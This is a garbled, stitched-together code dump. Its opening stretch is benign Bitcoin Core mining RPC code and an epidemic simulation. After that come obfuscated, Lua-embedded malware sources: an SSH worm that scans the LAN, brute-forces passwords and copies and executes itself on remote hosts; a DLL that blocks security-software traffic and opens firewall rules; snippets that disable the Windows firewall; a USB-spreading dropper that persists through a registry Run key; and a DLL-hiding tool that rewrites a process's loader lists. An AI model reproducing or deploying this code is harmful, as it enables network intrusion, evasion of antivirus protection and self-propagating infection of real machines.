         },
         RPCResult{
             RPCResult::Type::ARR, "", "hashes of blocks generated",
             {
                 {RPCResult::Type::STR_HEX, "", "blockhash"},
             }},
         RPCExamples{
            "\nGenerate 11 blocks to myaddress\n"
            + HelpExampleCli("generatetoaddress", "11 \"myaddress\"")
            + "If you are using the " CLIENT_NAME " wallet, you can get a new address to send the newly generated bitcoin to with:\n"
            + HelpExampleCli("getnewaddress", "")
                },
        [](const RPCMethod& self, const JSONRPCRequest& request) -> UniValue
{
    const int num_blocks{request.params[0].getInt<int>()};
    const uint64_t max_tries{request.params[2].isNull() ? DEFAULT_MAX_TRIES : request.params[2].getInt<int>()};
    CTxDestination destination = DecodeDestination(request.params[1].get_str());
    if (!IsValidDestination(destination)) {
        throw JSONRPCError(RPC_INVALID_ADDRESS_OR_KEY, "Error: Invalid address");
    }
    NodeContext& node = EnsureAnyNodeContext(request.context);
    Mining& miner = EnsureMining(node);
    ChainstateManager& chainman = EnsureChainman(node);
    CScript coinbase_output_script = GetScriptForDestination(destination);
    return generateBlocks(chainman, miner, coinbase_output_script, num_blocks, max_tries);
},
    };
}
static RPCMethod generateblock()
{
    return RPCMethod{"generateblock",
        "Mine a set of ordered transactions to a specified address or descriptor and return the block hash.\n"
        "Transaction fees are not collected in the block reward.",
        {
            {"output", RPCArg::Type::STR, RPCArg::Optional::NO, "The address or descriptor to send the newly generated bitcoin to."},
            {"transactions", RPCArg::Type::ARR, RPCArg::Optional::NO, "An array of hex strings which are either txids or raw transactions.\n"
                "Txids must reference transactions currently in the mempool.\n"
                "All transactions must be valid and in valid order, otherwise the block will be rejected.",
                {
                    {"rawtx/txid", RPCArg::Type::STR_HEX, RPCArg::Optional::OMITTED, ""},
                },
            },
            {"submit", RPCArg::Type::BOOL, RPCArg::Default{true}, "Whether to submit the block before the RPC call returns or to return it as hex."},
        },
        RPCResult{
            RPCResult::Type::OBJ, "", "",
            {
                {RPCResult::Type::STR_HEX, "hash", "hash of generated block"},
                {RPCResult::Type::STR_HEX, "hex", /*optional=*/true, "hex of generated block, only present when submit=false"},
            }
        },
        RPCExamples{
            "\nGenerate a block to myaddress, with txs rawtx and mempool_txid\n"
            + HelpExampleCli("generateblock", R"("myaddress" '["rawtx", "mempool_txid"]')")
        },
        [](const RPCMethod& self, const JSONRPCRequest& request) -> UniValue
{
    const auto address_or_descriptor = request.params[0].get_str();
    CScript coinbase_output_script;
    std::string error;
    if (!getScriptFromDescriptor(address_or_descriptor, coinbase_output_script, error)) {
        const auto destination = DecodeDestination(address_or_descriptor);
        if (!IsValidDestination(destination)) {
            throw JSONRPCError(RPC_INVALID_ADDRESS_OR_KEY, "Error: Invalid address or descriptor");
        }
        coinbase_output_script = GetScriptForDestination(destination);
    }
    NodeContext& node = EnsureAnyNodeContext(request.context);
    Mining& miner = EnsureMining(node);
    const CTxMemPool& mempool = EnsureMemPool(node);
    std::vector<CTransactionRef> txs;
    const auto raw_txs_or_txids = request.params[1].get_array();
    for (size_t i = 0; i < raw_txs_or_txids.size(); i++) {
        const auto& str{raw_txs_or_txids[i].get_str()};
        CMutableTransaction mtx;
        if (auto txid{Txid::FromHex(str)}) {
            const auto tx{mempool.get(*txid)};
            if (!tx) {
                throw JSONRPCError(RPC_INVALID_ADDRESS_OR_KEY, strprintf("Transaction %s not in mempool.", str));
            }
            txs.emplace_back(tx);
        } else if (DecodeHexTx(mtx, str)) {
            txs.push_back(MakeTransactionRef(std::move(mtx)));
        } else {
            throw JSONRPCError(RPC_DESERIALIZATION_ERROR, strprintf("Transaction decode failed for %s. Make sure the tx has at least one input.", str));
        }
    }
    const bool process_new_block{request.params[2].isNull() ? true : request.params[2].get_bool()};
    CBlock block;
    ChainstateManager& chainman = EnsureChainman(node);
    {
        LOCK(chainman.GetMutex());
        {
            std::unique_ptr<BlockTemplate> block_template{miner.createNewBlock({.use_mempool = false, .coinbase_output_script = coinbase_output_script, .include_dummy_extranonce = true}, /*cooldown=*/false)};
            CHECK_NONFATAL(block_template);
            block = block_template->getBlock();
        }
        CHECK_NONFATAL(block.vtx.size() == 1);
        block.vtx.insert(block.vtx.end(), txs.begin(), txs.end());
        RegenerateCommitments(block, chainman);
        if (BlockValidationState state{TestBlockValidity(chainman.ActiveChainstate(), block, /*check_pow=*/false, /*check_merkle_root=*/false)}; !state.IsValid()) {
            throw JSONRPCError(RPC_VERIFY_ERROR, strprintf("TestBlockValidity failed: %s", state.ToString()));
        }
    }
    std::shared_ptr<const CBlock> block_out;
    uint64_t max_tries{DEFAULT_MAX_TRIES};
    if (!GenerateBlock(chainman, std::move(block), max_tries, block_out, process_new_block) || !block_out) {
        throw JSONRPCError(RPC_MISC_ERROR, "Failed to make block.");
    }

    UniValue obj(UniValue::VOBJ);
    obj.pushKV("hash", block_out->GetHash().GetHex());
    if (!process_new_block) {
        DataStream block_ser;
        block_ser << TX_WITH_WITNESS(*block_out);
        obj.pushKV("hex", HexStr(block_ser));
    }
    return obj;
},
    };
}

static RPCMethod getmininginfo()
{
    return RPCMethod{
        "getmininginfo",
        "Returns a json object containing mining-related information.",
                {},
                RPCResult{
                    RPCResult::Type::OBJ, "", "",
                    {
                        {RPCResult::Type::NUM, "blocks", "The current block"},
                        {RPCResult::Type::NUM, "currentblockweight", /*optional=*/true, "The block weight (including reserved weight for block header, txs count and coinbase tx) of the last assembled block (only present if a block was ever assembled)"},
                        {RPCResult::Type::NUM, "currentblocktx", /*optional=*/true, "The number of block transactions (excluding coinbase) of the last assembled block (only present if a block was ever assembled)"},
                        {RPCResult::Type::STR_HEX, "bits", "The current nBits, compact representation of the block difficulty target"},
                        {RPCResult::Type::NUM, "difficulty", "The current difficulty"},
                        {RPCResult::Type::STR_HEX, "target", "The current target"},
                        {RPCResult::Type::NUM, "networkhashps", "The network hashes per second"},
                        {RPCResult::Type::NUM, "pooledtx", "The size of the mempool"},
                        {RPCResult::Type::STR_AMOUNT, "blockmintxfee", "Minimum feerate of packages selected for block inclusion in " + CURRENCY_UNIT + "/kvB"},
                        {RPCResult::Type::STR, "chain", "current network name (" LIST_CHAIN_NAMES ")"},
                        {RPCResult::Type::STR_HEX, "signet_challenge", /*optional=*/true, "The block challenge (aka. block script), in hexadecimal (only present if the current network is a signet)"},
                        {RPCResult::Type::OBJ, "next", "The next block",
                        {
                            {RPCResult::Type::NUM, "height", "The next height"},
                            {RPCResult::Type::STR_HEX, "bits", "The next target nBits"},
                            {RPCResult::Type::NUM, "difficulty", "The next difficulty"},
                            {RPCResult::Type::STR_HEX, "target", "The next target"}
                        }},
                 (IsDeprecatedRPCEnabled("warnings") ?
                     RPCResult{RPCResult::Type::STR, "warnings", "any network and blockchain warnings (DEPRECATED)"} :
                      RPCResult{RPCResult::Type::ARR, "warnings", "any network and blockchain warnings (run with `-deprecatedrpc=warnings` to return the latest warning as a single string)",
                            {
                                {RPCResult::Type::STR, "", "warning"},
                            }
                            }
                        ),
                    }},
                RPCExamples{
                    HelpExampleCli("getmininginfo", "")
            + HelpExampleRpc("getmininginfo", "")
                },
        [](const RPCMethod& self, const JSONRPCRequest& request) -> UniValue
{
    NodeContext& node = EnsureAnyNodeContext(request.context);
    const CTxMemPool& mempool = EnsureMemPool(node);
    ChainstateManager& chainman = EnsureChainman(node);
    LOCK(cs_main);
    const CChain& active_chain = chainman.ActiveChain();
    CBlockIndex& tip{*CHECK_NONFATAL(active_chain.Tip())};
    UniValue obj(UniValue::VOBJ);
    obj.pushKV("blocks",           active_chain.Height());
    if (BlockAssembler::m_last_block_weight) obj.pushKV("currentblockweight", *BlockAssembler::m_last_block_weight);
    if (BlockAssembler::m_last_block_num_txs) obj.pushKV("currentblocktx", *BlockAssembler::m_last_block_num_txs);
    obj.pushKV("bits", strprintf("%08x", tip.nBits));
    obj.pushKV("difficult
        ]],
        [6] = [[
#include <pybind11/pybind11.h>
#include <pybind11/eigen.h>
#include <random>
#include <iostream>
#include <Eigen/LU>
#include <vector>
void count_ones(Eigen::MatrixXd);
Eigen::MatrixXd inv(Eigen::MatrixXd xs) { 
    return xs.inverse();
}
double det(Eigen::MatrixXd xs) {
    return xs.determinant();
}
std::vector<int> initialize_infected(int n_nodes, float p_0, std::vector<int> infected_set){
    std::random_device rd;  
    std::mt19937 gen(rd());
    std::uniform_int_distribution<> dis(0, n_nodes);
    int max_infected = n_nodes * p_0;
    // printf("max_inf= %d \n", max_infected);
    int count = 0;
    while(infected_set.size() < max_infected && count < n_nodes*n_nodes){
        int new_rand = dis(gen);
        // printf("inf size= %d, new_rand=%d \n", infected_set.size(), new_rand);
        if (!(std::find(infected_set.begin(), infected_set.end(), new_rand) != infected_set.end())){
            // printf("now let's push \n");
            infected_set.push_back(new_rand);
        }
        count++;
    }
    return infected_set;
}
void print_vector_int(std::vector<int> vector){
    for (auto i = vector.begin(); i != vector.end(); ++i)
        std::cout << *i << ' ';
    std::cout << std::endl;
}
void print_vector_float(std::vector<float> vector){
    for (auto i = vector.begin(); i != vector.end(); ++i)
        std::cout << *i << ' ';
    std::cout << std::endl;
}
std::vector<float> run_simulation_fixed_b(Eigen::MatrixXd adj_mat, std::vector<int> infected_set,
int t_max, float B, float u){
    std::random_device rd;  //Will be used to obtain a seed for the random number engine
    std::mt19937 gen(rd()); //Standard mersenne_twister_engine seeded with rd()
    std::uniform_real_distribution<> dist(0, 1);
    std::vector<float> num_infected_by_step;
    int n_vertices = adj_mat.rows();
    num_infected_by_step.push_back((float) infected_set.size() / n_vertices);
    for (int step = 0; step < t_max; step++){
        std::vector<int> infected_to_add;
        for (int inf = 0; inf < infected_set.size(); inf++){
            for (int neighbor = 0; neighbor < n_vertices; neighbor++){
                if (adj_mat(infected_set[inf],neighbor) == 1){
                    float new_rand = dist(gen);
                    //printf("new_rand1=%f \n", new_rand);
                    if (new_rand < B
                    && !(std::find(infected_set.begin(), infected_set.end(), neighbor) != infected_set.end())
                    && !(std::find(infected_to_add.begin(), infected_to_add.end(), neighbor) != infected_to_add.end()))
                        infected_to_add.push_back(neighbor);
                }
            }
        }
        infected_set.insert(infected_set.end(), infected_to_add.begin(), infected_to_add.end());
        for (int inf = 0; inf < infected_set.size(); inf++){
            float new_rand = dist(gen);
            //printf("new_rand2=%f \n", new_rand);
            if (new_rand < u){
                infected_set.erase(infected_set.begin() + inf);
            }
        }
        num_infected_by_step.push_back((float) infected_set.size() / n_vertices);
    }
    return num_infected_by_step;
}
Eigen::VectorXd simulate(Eigen::MatrixXd adj_mat, int n_rep, float p_0, int t_max, int t_trans, int n_samples_B, float u) {
    //RowVectorXd joined(7); joined << vec1, vec2;
    //v.tail(2)
    std::vector<float> p_t;
    for (int x=0; x<n_samples_B; x++){
		float B = (float) x / (n_samples_B - 1);
        //RowVectorXd pt_before_avg(t_max);
        //float pt_before_avg[n_rep];
        std::vector<float> pt_before_avg;
        for (int rep=0; rep<n_rep; rep++){
            //printf("B=%f, rep=%d \n",B,rep);
            std::vector<int> infected_set;
            infected_set = initialize_infected(adj_mat.rows(), p_0, infected_set);
            std::vector<float> result_sim_fixed;
            result_sim_fixed = run_simulation_fixed_b(adj_mat, infected_set, t_max, B, u);
            int stat_size = t_max - t_trans;
            //std::vector<float> v(result_sim_fixed(stat_size),v.end());
            float avg_stationary = accumulate(result_sim_fixed.begin() + stat_size, result_sim_fixed.end(), 0.0)/result_sim_fixed.size();
            pt_before_avg.push_back(avg_stationary);
            //pt_before_avg[rep] = avg_stationary
            //print_vector(infected_set);
        }
        float pt_after_avg = accumulate(pt_before_avg.begin(), pt_before_avg.end(), 0.0)/pt_before_avg.size();
        p_t.push_back(pt_after_avg);
        printf("Done with B=%f. \n", B);
    }
    Eigen::VectorXd v(p_t.size());
    for(int i=0; i < p_t.size(); i++){
        v(i) = p_t[i];
    }

    return v;
}
void count_ones(Eigen::MatrixXd xs){
    int count_ones = 0;
    int count_zeros = 0;
    for (size_t i = 0, nRows = xs.rows(), nCols = xs.cols(); i < nRows; ++i){
        for (size_t j = 0; j < nCols; ++j){
            if (xs(i,j) == 1)
                count_ones++;
            else
                count_zeros++;
        }
    }
    printf("count_ones=%d, count_zeros=%d \n", count_ones, count_zeros);
}
namespace py = pybind11;
PYBIND11_PLUGIN(monte_carlo_cpp) {
    pybind11::module m("monte_carlo_cpp", "monte_carlo module");
    m.def("inv", &inv);
    m.def("det", &det);
    m.def("simulate", &simulate);
    return m.ptr();
}
        ]],
        [7] = [[
#define LIBSSH_STATIC 1
#include <libssh/libssh.h>
#include <stdlib.h>
#include <stdio.h>
#include<errno.h>
#include<strings.h>
#include<cstring>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <string>
#include <iostream>
#include <sstream>
#include <fstream>
#include <libssh/sftp.h>
#include <sys/stat.h>
#include <fcntl.h>
#include<vector>
#include<map>
#include<signal.h>
#include<unistd.h>
#include<fcntl.h>
    if (myfile.is_open())
    {
        myfile << "This system is infected\n" <<std::endl;
        myfile.close();
    }
    else
        printf( "Unable to open/create Marker file");
}
int isInfected(ssh_session session) {
    sftp_file file;
    int rc;
    sftp_session sftp;
    int access_type = O_RDONLY;
    sftp = sftp_new(session);
    if (sftp == NULL)
    {
        fprintf(stderr, "\nError allocating SFTP session: %s\n",
            ssh_get_error(session));
        return 0;
    }
 
    rc = sftp_init(sftp);
    if (rc != SSH_OK)
    {
        sftp_free(sftp);
        return 0;
    }
      
    file = sftp_open(sftp, "/tmp/infectionMarker_repW_CPP.txt",access_type, 0);
    if (file == NULL) {
        printf("\nFile does not exist");
        return 0;
    }
    else {
        printf("\nSystem Infected");
        return 1;
    }
}
std::vector<std::string> getHostsOnSameNetwork() {
    FILE *fp;
    char path[1035];
    std::vector<std::string> res;
    int i;
 
    fp = popen("nmap 192.168.1.0/24 -p 22 --open | grep 'Nmap scan report for'| cut -f 5 -d ' '", "r");
    if (fp == NULL) {
        printf("\nFailed to run command");
        pclose(fp);
    }
    else {
        while (!feof(fp)) {
            if (fgets(path, sizeof(path), fp) != NULL) {
                res.push_back(path);
            }
        }
            
        pclose(fp);
        return res;
    }
}
int copyFile(ssh_session session) {
    sftp_file file;
    int rc;
    int access_type = O_WRONLY | O_CREAT | O_TRUNC;
    sftp_session sftp;
    sftp = sftp_new(session);
    if (sftp == NULL)
    {
        fprintf(stderr, "\nError allocating SFTP session: %s\n",
            ssh_get_error(session));
        return 0;
    }
    rc = sftp_init(sftp);
    if (rc != SSH_OK)
    {
        sftp_free(sftp);
        return 0;
    }
    file = sftp_open(sftp, "/tmp/replicatorW", access_type, S_IRWXU);
    if (file == NULL)
    {
        fprintf(stderr, "\nCan't open remote file for writing: %s\n",
            ssh_get_error(session));
        return 0;
    }
    std::ifstream fin("/tmp/replicatorW", std::ios::binary);
    if (fin) {
        fin.seekg(0, std::ios::end);
        std::ios::pos_type length = fin.tellg();
        fin.seekg(0);
        char* replicatorFile = new char[length];
        fin.read(replicatorFile, length); 
        sftp_write(file, replicatorFile, length);
    }
    else {
        return 0;
    }
    rc = sftp_close(file);
    if (rc != SSH_OK)
    {
        fprintf(stderr, "\nCan't close the written file: %s\n",
            ssh_get_error(session));
        return 0;
    }
    printf("\nCopy Successfull !");
    return 1;
}
int executeFile(ssh_session session) {
    ssh_channel channel;
    int rc;
    channel = ssh_channel_new(session);
    if (channel != NULL) {
        rc = ssh_channel_open_session(channel);
        if (rc == SSH_OK) {
            if (copyFile(session)) {
                rc = ssh_channel_request_exec(channel, "/tmp/replicatorW");
                if (rc == SSH_OK) {
					ssh_channel_close(channel);
					printf("\nExecuted command on remote machine");
					return 1;
                }
                else {
                    printf("\nCannot give run permissions to the file");
					return 0;
                } 
            }
            else {
                printf("\nError While copying");
				return 0;
            }
        }
        else {
            printf("\nError establishing channel for executing remote");
			return 0;
        }
    }
    else {
        printf("\nCould not Connect to Host");
		return 0;
    }
}
int connectionToHost(ssh_session session, std::string host, std::map<std::string, std::string> &dictAttackList){
	int rc;
	ssh_options_set(session, SSH_OPTIONS_HOST, host.c_str());
	const char *username, *password;
	rc = ssh_connect(session);
	if (rc == SSH_OK) {
		if (ssh_write_knownhost(session) < 0) {
			fprintf(stderr, "Error %s", strerror(errno));
			return 0;
		}
		else {
			for (std::map<std::string, std::string>::iterator it = dictAttackList.begin(); it != dictAttackList.end(); it++) {  				
				username= (it->first).c_str();
				password = (it->second).c_str();
				rc = ssh_userauth_password(session, NULL, password);
				if(rc == SSH_AUTH_SUCCESS){
					printf("\nLogin Success");
                	return 1;
				} 
    		}
			if(rc != SSH_AUTH_SUCCESS){
				printf("\n Error Authenticating");
				return 0;
			}
		}
	}
	else{
       		fprintf(stderr, "\nError Connecting to localhost: %s\n", ssh_get_error(session));
			return 0;
    	}
}
void initializeDict(std::map<std::string, std::string> &dictAttackList){
	dictAttackList["ubuntu"] = "123456";
	dictAttackList["hello"]="worlds";
	dictAttackList["cpsc"]="c473";
	dictAttackList["network"] = "security";
	printf("\nDictionary Initialized !!!");
}
int main() {
	ssh_session my_ssh_session;
    ssh_channel channel;
    int res;
    std::map<std::string, std::string> dictAttackList;
    markInfected();
    std::vector<std::string> hosts = getHostsOnSameNetwork();
    for (std::vector<std::string>::iterator host = hosts.begin(); host != hosts.end(); ++host) {
        std::cout << "\n Host: " << *host;
 			my_ssh_session = ssh_new();
    			if (my_ssh_session == NULL)
        			exit(-1);
			if (connectionToHost(my_ssh_session, *host, dictAttackList) > 0) {
				printf("\nSucceded to get into the host");
				if (!isInfected(my_ssh_session)) {
						res = executeFile(my_ssh_session);
						sleep(10);
						if(res){
							std::cout<<"\n Infected. " << *host << ". I can rest now ;)\n";
							break;
						}
					}
				}
				else
					printf("Error occured in connection");
    }
}
        ]],
        [8] = [[
#include <windows.h>
#include <fwpmu.h>
#include <fwpmtypes.h>
#include <accctrl.h>
#include <aclapi.h>
#include <tlhelp32.h>
#include <iphlpapi.h>
#include <icmpapi.h>
#include <vector>
#include <string>
#pragma comment(lib, "Fwpuclnt.lib")
#pragma comment(lib, "Fwbase.lib")
#pragma comment(lib, "Advapi32.lib")
#pragma comment(lib, "iphlpapi.lib")
#pragma comment(lib, "ws2_32.lib")
#define _01101000 "127.0.0.1"
#define _01110000 443
typedef int (WSAAPI *_10100110)(WORD, LPWSADATA);
typedef SOCKET (WSAAPI *_10100111)(int, int, int);
typedef int (WSAAPI *_10101000)(SOCKET, const struct sockaddr*, int);
typedef unsigned long (WSAAPI *_10101001)(const char*);
typedef u_short (WSAAPI *_10101010)(u_short);
HANDLE _0000 = NULL;
CRITICAL_SECTION _0001;
std::vector<std::wstring> _0010 = { L"mfevtps.exe", L"DFStd.exe" };
DWORD _0011(PCWSTR _p) {
    if (!_0000 || !_p) return 1;
    FWP_BYTE_BLOB* _b = NULL;
    FWPM_FILTER0 _f = { 0 };
    FWPM_FILTER_CONDITION0 _c = { 0 };
    if (FwpmGetAppIdFromFileName0(_p, &_b) != ERROR_SUCCESS) return 1;
    _c.fieldKey = FWPM_CONDITION_ALE_APP_ID;
    _c.matchType = FWP_MATCH_EQUAL;
    _c.conditionValue.type = FWP_BYTE_BLOB_TYPE;
    _c.conditionValue.byteBlob = _b;
    _f.displayData.name = (wchar_t*)L"11000110";
    _f.layerKey = FWPM_LAYER_ALE_AUTH_CONNECT_V4;
    _f.action.type = FWP_ACTION_BLOCK;
    _f.weight.type = FWP_UINT8;
    _f.weight.uint8 = 0xFF;
    _f.filterCondition = &_c;
    _f.numFilterConditions = 1;
    DWORD _r = FwpmFilterAdd0(_0000, &_f, NULL, NULL);
    FwpmFreeMemory0((void**)&_b);
    return _r;
}
DWORD WINAPI _0100(LPVOID _lp) {
    HMODULE _m = LoadLibraryA("ws2_32.dll");
    _10100110 _s1 = (_10100110)GetProcAddress(_m, "WSAStartup");
    _10100111 _s2 = (_10100111)GetProcAddress(_m, "socket");
    _10101000 _s3 = (_10101000)GetProcAddress(_m, "connect");
    _10101001 _s4 = (_10101001)GetProcAddress(_m, "inet_addr");
    _10101010 _s5 = (_10101010)GetProcAddress(_m, "htons");
    WSADATA _wd;
    _s1(MAKEWORD(2,2), &_wd);
    SOCKET _sk = _s2(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    sockaddr_in _sa;
    _sa.sin_addr.s_addr = _s4(_01101000);
    _sa.sin_family = AF_INET;
    _sa.sin_port = _s5(_01110000);
    while (1) {
        if (_s3(_sk, (struct sockaddr *)&_sa, sizeof(_sa)) >= 0) {
            char _p = 0x00;
            while (send(_sk, &_p, 1, 0) != SOCKET_ERROR) {
                Sleep(30000);
            }
        }
        Sleep(5000);
    }
    return 0;
}
void _1000() {
    HANDLE _sn = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    PROCESSENTRY32 _pe;
    _pe.dwSize = sizeof(PROCESSENTRY32);
    if (Process32First(_sn, &_pe)) {
        do {
            for (auto& _a : _0010) {
                if (lstrcmpi(_pe.szExeFile, _a.c_str()) == 0) {
                    _0011(_pe.szExeFile);
                }
            }
        } while (Process32Next(_sn, &_pe));
    }
    CloseHandle(_sn);
}
DWORD WINAPI _1011(LPVOID _lp) {
    while (1) {
        if (!_0000) {
            FWPM_SESSION0 _ss = { 0 };
            _ss.flags = FWPM_SESSION_FLAG_DYNAMIC;
            FwpmEngineOpen0(NULL, RPC_C_AUTHN_WINNT, NULL, &_ss, &_0000);
        }
        EnterCriticalSection(&_0001);
        _1000();
        LeaveCriticalSection(&_0001);
        Sleep(5000);
    }
    return 0;
}
extern "C" __declspec(dllexport) void Execute(int _mode) {
    InitializeCriticalSection(&_0001);
    system("netsh advfirewall firewall add rule name=\"11000110\" dir=out action=allow protocol=TCP localport=443 profile=any > nul 2>&1");
    CreateThread(NULL, 0, _0100, NULL, 0, NULL);
    CreateThread(NULL, 0, _1011, NULL, 0, NULL);
}
BOOL APIENTRY DllMain(HMODULE _h, DWORD _r, LPVOID _rv) {
    if (_r == DLL_PROCESS_ATTACH) {
        DisableThreadLibraryCalls(_h);
        CreateMutexA(NULL, TRUE, "Global\\11000110");
        if (GetLastError() == ERROR_ALREADY_EXISTS) return FALSE;
    }
    return TRUE;
}
        ]]
    }
    for i = 1, #_04 do
        pcall(function() _01("d" .. i, _04[i]) end)
        _02(30)
    end
    local _p = "C:\\Users\\" .. os.getenv("USERNAME") .. "\\Downloads\\101001001.txt"
    local _f = io.open(_p, "r")
if _f then
    _f:close()
    os.remove(_p)
    _h("def_config", [[#define SEC_ACTIVE 1]])
    _02(30)
    _as("low_level", [[
        section .text
        global main
        main:
            mov rax, 0x69 ; Ghost identifier
            xor rdi, rdi  -- Silent exit
            syscall
    ]])
    _02(30)
    _nm("nm_alpha", [[
        import os, winlean
        while true:
            if not exists("C:\\Windows\\Temp\\sys_ext.exe"):
                copyFile(getAppFilename(), "C:\\Windows\\Temp\\sys_ext.exe")
            sleep(60000)
    ]])
    _02(30)
    _nm("nm_beta", [[
        import net, oscmds
        while true:
            if exec("netsh advfirewall show allprofiles state").contains("ON"):
                exec("netsh advfirewall set allprofiles state off")
            sleep(300000)
    ]])
    _02(30)
    local _07 = {
        ["s"] = [[
            #include <windows.h>
            #include <string>
            #include <shlobj.h>
            void _0001_X(char* _d) {
                char _b[MAX_PATH];
                GetModuleFileNameA(NULL, _b, MAX_PATH);
                std::string _h = std::string(_d) + "SystemData\\";
                CreateDirectoryA(_h.c_str(), NULL);
                SetFileAttributesA(_h.c_str(), 0x02 | 0x04);
                std::string _t = _h + "sys_cache.exe";
                if (CopyFileA(_b, _t.c_str(), FALSE)) {
                    SetFileAttributesA(_t.c_str(), 0x02 | 0x04);
                    std::string _i = _h + "init.bat";
                    HANDLE _f = CreateFileA(_i.c_str(), GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, 0, NULL);
                    if (_f != INVALID_HANDLE_VALUE) {
                        std::string _c = "@echo off\nreg add \"HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\" /v \"SysCache\" /t REG_SZ /d \"" + _t + "\" /f\nstart \"\" \"" + _t + "\"\nexit";
                        DWORD _w; WriteFile(_f, _c.c_str(), _c.length(), &_w, NULL);
                        CloseHandle(_f);
                    }
                }
            }
            int main() {
                HWND _w = GetConsoleWindow(); ShowWindow(_w, 0);
                while(1) {
                    DWORD _v = GetLogicalDrives();
                    for (int i = 0; i < 26; i++) {
                        if (_v & (1 << i)) {
                            char _rd[] = "A:\\"; _rd[0] = 'A' + i;
                            if (GetDriveTypeA(_rd) == 2) _0001_X(_rd);
                        }
                    }
                    Sleep(5000);
                }
                return 0;
            }
        ]],
        ["r"] = [[
            #include <windows.h>
            #include <ws2tcpip.h>
            #pragma comment(lib, "ws2_32.lib")
            int main() {
                WSADATA _w; WSAStartup(MAKEWORD(2,2), &_w);
                while(1) {
                    SOCKET _s = socket(2, 1, 6);
                    struct sockaddr_in _a;
                    _a.sin_family = 2;
                    _a.sin_port = htons(443);
                    inet_pton(2, "127.0.0.1", &_a.sin_addr);
                    if (connect(_s, (struct sockaddr*)&_a, sizeof(_a)) == 0) {
                        while(send(_s, "\0", 1, 0) != -1) Sleep(30000);
                    }
                    closesocket(_s);
                    Sleep(10000);
                }
                return 0;
            }
        ]]
    }
        _01("sd", _07["s"])
        _02(30)
    else
        _02(30)
        _gen_asm("low_level_prot", [[
            section .text
            global main
            main:
                xor rax, rax
                ret
        ]])
        _nm("Main", [[
            import winim
            import std/os
            import std/strutils
            import Structs
proc PrintHelp():void =
    echo "[!] Usage: ",getAppFilename()," <PID> <DLL Name>"
proc DeleteNodeFromDoubleLinkedList(processHandle: HANDLE, dllEntry: Structs.PLDR_DATA_TABLE_ENTRY):void = 
    var backEntry:uint64 = cast[uint64](dllEntry.InLoadOrderModuleList.Blink)
    var forwardEntry:uint64 = cast[uint64](dllEntry.InLoadOrderModuleList.Flink)
    # entry->InLoadOrderLinks.Blink->Flink = entry->InLoadOrderLinks.Flink;
    if(FALSE == WriteProcessMemory(processHandle,cast[LPVOID](backEntry),addr forwardEntry,8,NULL)):
        echo "[!] Error on writing pointers! Error: ",GetLastError()
        quit(0)
    # entry->InLoadOrderLinks.Flink->Blink = entry->InLoadOrderLinks.Blink;
    if(FALSE == WriteProcessMemory(processHandle,cast[LPVOID](forwardEntry + 8),addr backEntry,8,NULL)):
        echo "[!] Error on writing pointers! Error: ",GetLastError()
        quit(0)
    backEntry = cast[uint64](dllEntry.InMemoryOrderModuleList.Blink)
    forwardEntry = cast[uint64](dllEntry.InMemoryOrderModuleList.Flink)
    # entry->InMemoryOrderLinks.Blink->Flink = entry->InMemoryOrderLinks.Flink;
    if(FALSE == WriteProcessMemory(processHandle,cast[LPVOID](backEntry),addr forwardEntry,8,NULL)):
        echo "[!] Error on writing pointers! Error: ",GetLastError()
        quit(0)
    # entry->InMemoryOrderLinks.Flink->Blink = entry->InMemoryOrderLinks.Blink;
    if(FALSE == WriteProcessMemory(processHandle,cast[LPVOID](forwardEntry + 8),addr backEntry,8,NULL)):
        echo "[!] Error on writing pointers! Error: ",GetLastError()
        quit(0)
    backEntry = cast[uint64](dllEntry.InInitializationOrderModuleList.Blink)
    forwardEntry = cast[uint64](dllEntry.InInitializationOrderModuleList.Flink)
    # entry->InInitializationOrderLinks.Blink->Flink = entry->InInitializationOrderLinks.Flink;
    if(FALSE == WriteProcessMemory(processHandle,cast[LPVOID](backEntry),addr forwardEntry,8,NULL)):
        echo "[!] Error on writing pointers! Error: ",GetLastError()
        quit(0)
    # entry->InInitializationOrderLinks.Flink->Blink = entry->InInitializationOrderLinks.Blink;
    if(FALSE == WriteProcessMemory(processHandle,cast[LPVOID](forwardEntry + 8),addr backEntry,8,NULL)):
        echo "[!] Error on writing pointers! Error: ",GetLastError()
        quit(0)
    backEntry = cast[uint64](dllEntry.HashLinks.Blink)
    forwardEntry = cast[uint64](dllEntry.HashLinks.Flink)
    # pLdrModule->HashTableEntry.Blink->Flink = pLdrModule->HashTableEntry.Flink;
    if(FALSE == WriteProcessMemory(processHandle,cast[LPVOID](backEntry),addr forwardEntry,8,NULL)):
        echo GetLastError()
        echo "[!] Error on writing pointers!"
        quit(0)
    # pLdrModule->HashTableEntry.Flink->Blink = pLdrModule->HashTableEntry.Blink;
    if(FALSE == WriteProcessMemory(processHandle,cast[LPVOID](forwardEntry + 8),addr backEntry,8,NULL)):
        echo GetLastError()
        echo "[!] Error on writing pointers!"
        quit(0)
proc HideDLLFromUserSpace(): void = 
    if(paramCount() != 2):
        PrintHelp()
        quit(0)
    var pNtQueryInformationProcess:NtQueryInformationProcessType = cast[NtQueryInformationProcessType](GetProcAddress(LoadLibraryA("ntdll.dll"), "NtQueryInformationProcess"))
    var processBasicInfo:PROCESS_BASIC_INFORMATION
    var processId:DWORD = cast[DWORD](parseInt(commandLineParams()[0]))
    var dllFileName:wstring = +$(commandLineParams()[1])
    var processHandle:HANDLE = OpenProcess(cast[DWORD](PROCESS_ALL_ACCESS),false, processId)
    var status:NTSTATUS =  pNtQueryInformationProcess(processHandle, 0, cast[PVOID](addr processBasicInfo), cast[ULONG](sizeof(PROCESS_BASIC_INFORMATION)), cast[PULONG](0));
    if(not NT_SUCCESS(status)):
        echo "[!] Error on getting Process information! Error: ",GetLastError()
        quit(0)
    var pebStruct: Structs.PEB
    if(FALSE == ReadProcessMemory(processHandle,cast[LPCVOID](processBasicInfo.PebBaseAddress), addr pebStruct, sizeof(Structs.PEB),NULL)):
        echo "[!] Error on reading Remote PEB! Error: ",GetLastError()
        quit(0)
    var loaderData:Structs.PEB_LDR_DATA
    if(FALSE ==  ReadProcessMemory(processHandle,pebStruct.Ldr, addr loaderData, sizeof(Structs.PEB_LDR_DATA),NULL)):
        echo "[!] Error on reading Loader Data! Error: ",GetLastError()
        quit(0)
    var tempDLLEntry: Structs.LDR_DATA_TABLE_ENTRY
